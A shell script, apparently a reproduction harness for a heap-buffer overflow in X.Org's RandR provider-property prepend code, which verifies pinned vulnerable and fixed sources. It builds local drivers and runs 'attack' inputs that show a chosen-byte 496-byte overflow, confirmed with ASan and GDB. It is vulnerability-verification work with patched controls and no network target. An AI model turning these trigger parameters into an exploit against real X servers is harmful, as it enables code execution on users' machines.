#!/bin/sh
# Replayable harness for CVE-2026-93521 (X.Org RRChangeProviderProperty
# PropModePrepend size/offset error). All inputs are local; no network target.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence
P=0
F=0
pass() { printf 'PASS %s\n' "$1"; P=$((P + 1)); }
fail() { printf 'FAIL %s\n' "$1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }

V=../src/pinned
VULN=$V/rrproviderproperty-21.1.24.c
FIX=$V/rrproviderproperty-21.1.25.c
PATCH=$V/5dc9efd5a199.patch
HDR=$V/randrstr-21.1.24.h

# --- source pins -----------------------------------------------------------
[ "$(sha "$VULN")" = ecaa9172e71683fd07a23109d5294be86f7aa25109891f0437c212dd1decf6fb ] && pass pin-vuln-12124 || fail pin-vuln-12124
[ "$(sha "$FIX")" = 06b9f7e6a91df841bb35f5cd8c781de0b2e4fe53e4ed8b05af28ef6e1185ed99 ] && pass pin-fixed-12125 || fail pin-fixed-12125
[ "$(sha "$PATCH")" = a8afb8fe4ec8c6ee54c896c154aa1d9d11f8dc76c1ad7c264da137606e464d65 ] && pass pin-fix-patch || fail pin-fix-patch
[ "$(sha "$HDR")" = 7985ceec72963a7128a79c7cc200f9b021070e68ba7e2574a74ed81ef9420b5d ] && pass pin-randrstr || fail pin-randrstr
[ "$(sed -n '135,253p' "$VULN" | sha256sum | cut -d' ' -f1)" = "$(sed -n '4,$p' fn-vuln.inc | sha256sum | cut -d' ' -f1)" ] && pass verbatim-vuln-sink || fail verbatim-vuln-sink
[ "$(sed -n '135,253p' "$FIX" | sha256sum | cut -d' ' -f1)" = "$(sed -n '3,$p' fn-fixed.inc | sha256sum | cut -d' ' -f1)" ] && pass verbatim-fixed-sink || fail verbatim-fixed-sink
CFLAGS='-g -O0 -fno-omit-frame-pointer'
WRAP='-Wl,--wrap=malloc,--wrap=free'
gcc $CFLAGS -o driver-plain driver.c 2>evidence/build-plain.log && pass build-gcc-plain || fail build-gcc-plain
gcc $CFLAGS -fsanitize=address -o driver-asan driver.c 2>>evidence/build-plain.log && pass build-gcc-asan || fail build-gcc-asan
gcc $CFLAGS -DFIXED -o driver-fixed driver.c 2>>evidence/build-plain.log && pass build-gcc-fixed || fail build-gcc-fixed
clang $CFLAGS -fsanitize=address -o driver-clang-asan driver.c 2>evidence/build-clang.log && pass build-clang-asan || fail build-clang-asan
gcc -g3 -O0 -fno-omit-frame-pointer -DWRAP_ARENA $WRAP -o marker driver.c 2>>evidence/build-plain.log && pass build-gcc-marker || fail build-gcc-marker
gcc -g3 -O0 -fno-omit-frame-pointer -DFIXED -DWRAP_ARENA $WRAP -o marker-fixed driver.c 2>>evidence/build-plain.log && pass build-gcc-marker-fixed || fail build-gcc-marker-fixed

# --- chosen-byte overflow, arena layout ------------------------------------
./marker 128 4 2 0x41 >evidence/plain-attack-41.out 2>&1
has evidence/plain-attack-41.out 'ALLOC=528 PROP_SIZE=4' && has evidence/plain-attack-41.out 'OLD_OFF=512 WRITE_END=1024 OVERFLOW_START=528 OVERFLOW_LEN=496' && has evidence/plain-attack-41.out 'FIRST=0x41 LAST=0x44 EXPECT_FIRST=0x41 EXPECT_LAST=0x44 MATCH=YES' && pass plain-attack-chosen-41 || fail plain-attack-chosen-41
./marker 128 4 2 0x51 >evidence/plain-attack-51.out 2>&1
has evidence/plain-attack-51.out 'FIRST=0x51 LAST=0x54' && has evidence/plain-attack-51.out 'MATCH=YES' && pass plain-attack-chosen-51 || fail plain-attack-chosen-51
./marker 64 4 2 0x41 >evidence/plain-attack-64.out 2>&1
has evidence/plain-attack-64.out 'ALLOC=272 PROP_SIZE=4' && has evidence/plain-attack-64.out 'OVERFLOW_LEN=240' && pass plain-attack-64 || fail plain-attack-64
./marker 4 128 2 0x41 >evidence/plain-safe-prepend.out 2>&1
has evidence/plain-safe-prepend.out 'OVERFLOW=NONE MATCH=YES' && pass plain-safe-prepend-lge || fail plain-safe-prepend-lge
./marker 128 4 0 0x41 >evidence/plain-safe-replace.out 2>&1
has evidence/plain-safe-replace.out 'OVERFLOW=NONE MATCH=YES' && pass plain-safe-replace || fail plain-safe-replace
./marker 128 4 1 0x41 >evidence/plain-safe-append.out 2>&1
has evidence/plain-safe-append.out 'OVERFLOW=NONE MATCH=YES' && pass plain-safe-append || fail plain-safe-append
./marker-fixed 128 4 2 0x41 >evidence/fixed-attack.out 2>&1
has evidence/fixed-attack.out 'PROP_SIZE=132' && has evidence/fixed-attack.out 'OLD_OFF=16 WRITE_END=528 OVERFLOW_START=528 OVERFLOW_LEN=0' && has evidence/fixed-attack.out 'OVERFLOW=NONE' && pass fixed-no-overflow || fail fixed-no-overflow

# --- ASan: true store, both compilers; fixed and safe controls clean -------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan 4 128 2 0x41 >evidence/asan-safe.out 2>&1
[ $? -eq 0 ] && ! has evidence/asan-safe.out 'AddressSanitizer' && pass asan-safe-clean || fail asan-safe-clean
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan 128 4 2 0x41 >evidence/asan-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-attack.out 'heap-buffer-overflow' && has evidence/asan-attack.out 'WRITE of size 512' && has evidence/asan-attack.out 'fn-vuln.inc:83' && has evidence/asan-attack.out '528-byte region' && pass asan-gcc-attack || fail asan-gcc-attack
env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan 128 4 2 0x41 >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'heap-buffer-overflow' && has evidence/asan-clang-attack.out 'fn-vuln.inc:83' && pass asan-clang-attack || fail asan-clang-attack
env ASAN_OPTIONS=detect_leaks=0 ./driver-fixed 128 4 2 0x41 >evidence/fixed-asan-attack.out 2>&1
[ $? -eq 0 ] && ! has evidence/fixed-asan-attack.out 'AddressSanitizer' && has evidence/fixed-asan-attack.out 'PROP_SIZE=132' && pass fixed-asan-clean || fail fixed-asan-clean

# --- GDB: sink offset observed on the verbatim line ------------------------
if command -v gdb >/dev/null 2>&1; then
    gdb -q -batch -x gdb-chosen.cmd ./marker >evidence/gdb-chosen.out 2>&1
    has evidence/gdb-chosen.out 'SINK_PRE len=4 old_size=128 delta=512' && has evidence/gdb-chosen.out 'OVERFLOW_LEN=496' && pass gdb-chosen-offset || fail gdb-chosen-offset
else
    fail gdb-chosen-offset
fi

printf 'RUN_ALL_OK %d PASS / %d FAIL\n' "$P" "$F"
[ "$F" -eq 0 ]
